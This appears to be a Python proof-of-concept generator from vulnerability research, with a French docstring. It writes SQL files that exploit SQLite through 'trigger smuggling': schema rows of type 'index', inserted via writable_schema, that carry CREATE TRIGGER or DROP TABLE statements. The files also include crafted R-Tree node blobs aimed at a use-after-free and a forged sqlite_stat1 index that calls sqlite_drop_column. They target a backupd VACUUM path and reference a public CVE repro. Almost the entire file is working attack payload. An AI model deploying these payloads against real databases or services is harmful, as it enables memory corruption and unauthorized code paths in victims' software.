#!/usr/bin/env python3
"""gen_trig.py <outdir>

Genere les montages de test de reachabilite des Issues 7 (R-Tree UAF) et 8
(sqlite_drop_column) pendant le VACUUM READONLY de backupd, via le
« trigger smuggling » type='index' (+ CREATE TRIGGER) de la repro publique
CVE-2026-145459, ou via des lignes type='index' dont le SQL est execute par
execSql (qui n'accepte que les SQL commencant par CRE ou INS).

  t7_trigger.sql    : trigger AFTER INSERT ON t -> UPDATE OR REPLACE rt (non qualifie)
  t7b_mainrt.sql    : idem mais UPDATE OR REPLACE main.rt
  t7c_rootpage1.sql : ligne vtab rt forcee rootpage=1 (pour creation dans vacuum_db)
  t8_plain.sql      : schema sqlite_stat1 piege (temoin : DROP TABLE declenche l'Issue 8)
  t8_drop_row.sql   : + ligne type='index' SQL 'DROP TABLE t_drop'
  t8_drop_trig.sql  : DROP TABLE dans un trigger
  t8_idx.sql        : ligne type='index' SQL CREATE INDEX ... sqlite_drop_column(...)
  t8_idx2.sql       : ligne type='table' rootpage=0 SQL CREATE INDEX ... (non executee)

Chaque fichier est execute par le shell 3.54.0 ; la base est creee dans outdir.
"""
import os
import sys

NODE7 = (
    "CREATE VIRTUAL TABLE rt USING rtree(id, x1, x2);\n"
    "INSERT INTO rt VALUES(1, 0, 10);\n"
    "INSERT INTO rt VALUES(2, 0, 10);\n"
    "DELETE FROM rt_node;\n"
    "DELETE FROM rt_rowid;\n"
    "DELETE FROM rt_parent;\n"
    "INSERT INTO rt_node VALUES(1, unhex(\n"
    "   '00010003' ||\n"
    "   '00000000000000030000000000000000' ||\n"
    "   '00000000000000040000000000000000' ||\n"
    "   '00000000000000010000000000000000' ||\n"
    "   hex(zeroblob(968))\n"
    "));\n"
    "INSERT INTO rt_node VALUES(3, unhex(\n"
    "   '00000002' ||\n"
    "   '00000000000000020000000000000000' ||\n"
    "   '00000000000000010000000000000000' ||\n"
    "   hex(zeroblob(984))\n"
    "));\n"
    "INSERT INTO rt_node VALUES(2, unhex(\n"
    "   '00000001' ||\n"
    "   '00000000000000020000000000000000' ||\n"
    "   hex(zeroblob(1000))\n"
    "));\n"
    "INSERT INTO rt_parent VALUES(2, 3);\n"
    "INSERT INTO rt_parent VALUES(3, 1);\n"
    "INSERT INTO rt_rowid VALUES(2, 2);\n"
    "INSERT INTO rt_rowid VALUES(1, 1);\n"
)

STAT8 = (
    "CREATE TABLE t_drop(a INT);\n"
    "CREATE TABLE fake_stat1(tbl, idx, stat);\n"
    "INSERT INTO fake_stat1 VALUES('t_drop', 'idx', '1');\n"
    "CREATE INDEX idx_stat1 ON fake_stat1(tbl);\n"
    "PRAGMA writable_schema = ON;\n"
    "UPDATE sqlite_schema\n"
    "    SET name = 'sqlite_stat1',\n"
    "        tbl_name = 'sqlite_stat1',\n"
    "        sql = 'CREATE TABLE sqlite_stat1(tbl, idx, stat)'\n"
    "  WHERE name = 'fake_stat1';\n"
    "UPDATE sqlite_schema\n"
    "    SET tbl_name = 'sqlite_stat1',\n"
    "        sql = 'CREATE INDEX idx_stat1 ON\n"
    "sqlite_stat1(sqlite_drop_column(100, ''CREATE TABLE x(a, b)'', 0))'\n"
    "  WHERE name = 'idx_stat1';\n"
    "PRAGMA writable_schema = RESET;\n"
)


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    os.makedirs(out, exist_ok=True)
    head = ".bail off\n.open '%s'\n.dbconfig defensive off\n"

    def write(name, body):
        db = os.path.join(out, name + ".db")
        open(os.path.join(out, name + ".sql"), "w").write(head % db + body)

    # --- Issue 7
    write("t7_trigger", NODE7 +
          "CREATE TABLE t(a);\nINSERT INTO t VALUES(42);\n"
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p7','t',0,'CREATE TRIGGER p7 AFTER INSERT ON t BEGIN "
          "UPDATE OR REPLACE rt SET id=2 WHERE id=1; END');\n"
          "PRAGMA writable_schema=RESET;\n")
    write("t7b_mainrt", NODE7 +
          "CREATE TABLE t(a);\nINSERT INTO t VALUES(42);\n"
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p7','t',0,'CREATE TRIGGER p7 AFTER INSERT ON t BEGIN "
          "UPDATE OR REPLACE main.rt SET id=2 WHERE id=1; END');\n"
          "PRAGMA writable_schema=RESET;\n")
    write("t7c_rootpage1", NODE7 +
          "CREATE TABLE t(a);\nINSERT INTO t VALUES(42);\n"
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "UPDATE sqlite_schema SET rootpage=1 WHERE name='rt';\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p7','t',0,'CREATE TRIGGER p7 AFTER INSERT ON t BEGIN "
          "UPDATE OR REPLACE rt SET id=2 WHERE id=1; END');\n"
          "PRAGMA writable_schema=RESET;\n")
    # --- Issue 8
    write("t8_plain", STAT8)
    write("t8_drop_row", STAT8 +
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p8','t_drop',0,'DROP TABLE t_drop');\n"
          "PRAGMA writable_schema=RESET;\n")
    write("t8_drop_trig", STAT8 +
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p8','t_drop',0,'CREATE TRIGGER p8 AFTER INSERT ON t_drop BEGIN "
          "DROP TABLE t_drop; END');\n"
          "PRAGMA writable_schema=RESET;\n")
    write("t8_idx",
          "CREATE TABLE t_drop(a INT);\nINSERT INTO t_drop VALUES(1);\n"
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'index','p8','t_drop',0,'CREATE INDEX zz ON t_drop("
          "sqlite_drop_column(100, ''CREATE TABLE x(a, b)'', 0))');\n"
          "PRAGMA writable_schema=RESET;\n")
    write("t8_idx2",
          "CREATE TABLE t_drop(a INT);\nINSERT INTO t_drop VALUES(1);\n"
          "CREATE VIEW pwn AS SELECT 1 AS z;\n"
          "PRAGMA writable_schema=ON;\n"
          "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
          "'table','p8','t_drop',0,'CREATE INDEX zz ON t_drop("
          "sqlite_drop_column(100, ''CREATE TABLE x(a, b)'', 0))');\n"
          "PRAGMA writable_schema=RESET;\n")
    print("gen_trig: t7_trigger t7b_mainrt t7c_rootpage1 t8_plain t8_drop_row "
          "t8_drop_trig t8_idx t8_idx2")


if __name__ == "__main__":
    main()
